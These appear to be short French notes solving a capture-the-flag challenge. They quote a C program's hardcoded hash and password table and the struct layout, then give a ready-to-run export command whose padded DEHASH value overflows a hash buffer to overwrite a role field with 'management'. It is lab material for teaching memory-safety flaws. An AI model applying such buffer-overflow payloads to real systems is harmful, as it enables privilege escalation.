const char* rainbow[5][2] = {
    {"<redacted-hash>", "EPI{redacted}"},
    {"f02368945726d5fc2a14eb576f7276c0", "bonjour"},
    {"60d3445af1ae382994cec66b619bd2d8", "<REDACTED>"},
    {"d78b6f30225cdc811adfe8d4e7c9fd34", "hack"},
    {"7007296521223107d3445ea0db5a04f9", "ecorp"}
  };

hash entrer en dur dans le code

"if (!strncmp(hash, rainbow[i][0], 32))"

lis les 32 premiers caracteres du hash entrer en parametres

struct {
    char hash[151];
    char role[64];
  }

le hash fait 151 caracteres max

if (!strcmp(locals.role, "management"))

il faut reecrire sur le role pour y mettre "management"

char *ptr = getenv("DEHASH");

le hash est a entrer dans l'environnement

type de hash a entrer dans l'environnement : 

<redacted-hash>aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaamanagement

commande a taper dans le shell:

export DEHASH=<redacted-hash>aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaamanagement